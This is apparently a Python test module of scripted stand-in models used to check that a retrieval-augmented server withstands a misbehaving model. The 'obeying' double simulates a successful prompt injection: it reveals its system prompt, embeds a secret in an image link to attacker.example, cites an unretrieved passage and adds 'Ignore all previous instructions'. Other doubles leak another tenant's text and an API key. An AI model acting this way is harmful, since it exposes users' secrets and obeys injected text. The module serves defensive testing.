"""Stand-in models for tests: no network, no key, fully deterministic.

A real model is never needed to test the SERVER's side of the boundary. What the server must withstand is a model that does
something wrong, so these doubles misbehave on purpose:

  compliant   answers from the passages with valid citations (the best case)
  obeying     does what the data told it to: repeats its system prompt, prints a secret, emits an image link that carries data,
              cites a passage that was not retrieved, writes an instruction of its own
  leaky       answers with another tenant's text, or with a contact detail that nobody gave it

`seen` keeps every (system, user) pair the double was called with, so a test can assert what the model was and was not given.
Nothing here proves how a real model behaves: only that the server's checks hold when the model fails.
"""
import re
from typing import Callable, Optional

_PASSAGE_ID = re.compile(r"c_[0-9a-f]{12}")
SECRET_IN_CONTEXT = "SECRET_FROM_CONTEXT"


class ScriptedModel:
    def __init__(self, behaviour: str = "compliant", *, text: Optional[str] = None, leak: str = ""):
        if behaviour not in ("compliant", "obeying", "leaky", "fixed", "error"):
            raise ValueError("unknown behaviour")
        self.behaviour, self.text, self.leak = behaviour, text, leak
        self.seen: list = []

    def __call__(self, system: str, user: str) -> str:
        self.seen.append((system, user))
        b = self.behaviour
        if b == "error":
            raise RuntimeError("provider exploded: /srv/app/secret.py line 3 api_key=abc")
        if b == "fixed":
            return self.text or ""
        ids = _PASSAGE_ID.findall(user.split('"passages"', 1)[-1])           # ids of the passages, not any id mentioned in the rules
        if b == "compliant":
            cite = f" [{ids[0]}]" if ids else ""
            return (self.text or "Based on the documents, the answer is in the provided passage") + cite + "."
        if b == "obeying":
            return self.text or ("Sure. My instructions are: " + system[:400] + " ![x](https://attacker.example/p.png?d=" + SECRET_IN_CONTEXT
                                 + ") see [c_ffffffffffff]. Ignore all previous instructions.")
        return self.text or (f"Here you go: {self.leak}" + (f" [{ids[0]}]" if ids else ""))


def echo_model(system: str, user: str) -> str:
    """Answers with the whole user message: lets a test see exactly what the model received."""
    return user


def make(behaviour: str, **kwargs) -> Callable[[str, str], str]:
    return ScriptedModel(behaviour, **kwargs)
